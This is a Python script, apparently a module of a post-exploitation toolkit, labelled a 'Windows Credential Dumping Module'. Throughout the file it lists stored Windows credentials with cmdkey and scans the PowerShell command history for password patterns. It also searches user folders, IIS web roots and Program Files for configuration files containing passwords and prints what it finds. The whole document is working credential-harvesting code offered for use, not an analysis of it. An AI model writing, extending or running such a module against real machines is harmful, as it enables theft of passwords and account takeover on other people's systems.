import subprocess
import os
import re

def run_command(command, check=False):
    """Helper to run shell commands and return output, with optional error checking."""
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, check=check)
        if check and result.returncode != 0:
            print(f"Command failed: {command}\nStderr: {result.stderr.strip()}")
        return result.stdout.strip()
    except Exception as e:
        return f"Error executing command '{command}': {e}"

def list_stored_credentials():
    """Lists credentials stored by the current user using cmdkey."""
    print("[+] Listing stored credentials (cmdkey /list)...")
    output = run_command("cmdkey /list")
    if output and "No credentials stored" not in output:
        print("    Found stored credentials:")
        print(f"        {output}")
    else:
        print("    No stored credentials found.")
    return output

def check_powershell_history():
    """Checks PowerShell history for cleartext credentials."""
    print("[+] Checking PowerShell history for cleartext credentials...")
    # Common PowerShell history file location
    ps_history_path = os.path.expanduser("~\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadline\\ConsoleHost_history.txt")
    if os.path.exists(ps_history_path):
        with open(ps_history_path, 'r', errors='ignore') as f:
            history_content = f.read()
            # Simple regex to find common credential patterns (e.g., password=, -pass, ://user:pass@)
            patterns = ["password=", "-pass", "user=", ":\\/\\/.*:.*@"]
            found_creds = []
            for pattern in patterns:
                for line in history_content.splitlines():
                    if re.search(pattern, line, re.IGNORECASE):
                        found_creds.append(line)
            if found_creds:
                print("    Found potential credentials in PowerShell history:")
                for cred in found_creds:
                    print(f"        - {cred}")
            else:
                print("    No obvious cleartext credentials found in PowerShell history.")
        return history_content
    else:
        print("    PowerShell history file not found.")
    return None

def find_config_creds():
    """Searches for credentials in common Windows configuration files."""
    print("[+] Searching for credentials in common configuration files...")
    # Example: web.config, application.properties, connection strings
    # This is a very basic search and would need to be expanded significantly
    search_paths = [
        os.path.expanduser("~\\Desktop"),
        os.path.expanduser("~\\Documents"),
        "C:\\inetpub\\wwwroot", # Common IIS path
        "C:\\Program Files",
        "C:\\Program Files (x86)"
    ]
    found_creds = {}
    for path in search_paths:
        if os.path.exists(path):
            # Look for files with common credential extensions or names
            output = run_command(f"dir /s /b \"{path}\" | findstr /i \".config .xml .ini .properties .json .txt\"")
            if output:
                for file_path in output.splitlines():
                    try:
                        with open(file_path, 'r', errors='ignore') as f:
                            content = f.read()
                            # Simple keyword search for credentials
                            if "password" in content.lower() or "credential" in content.lower():
                                print(f"    Found potential credentials in {file_path} (partial content):")
                                print(f"        {content[:200]}...")
                                found_creds[file_path] = content
                    except Exception:
                        pass # Ignore files we can't read
    if not found_creds:
        print("    No common config files with credentials found.")
    return found_creds

def run(args):
    print("\n--- Running Windows Credential Dumping Module ---")
    print(f"Arguments received: {args}")

    results = {}
    results['stored_credentials'] = list_stored_credentials()
    results['powershell_history'] = check_powershell_history()
    results['config_file_creds'] = find_config_creds()

    print("--- Windows Credential Dumping Module Finished ---")
    return results

if __name__ == "__main__":
    run([])
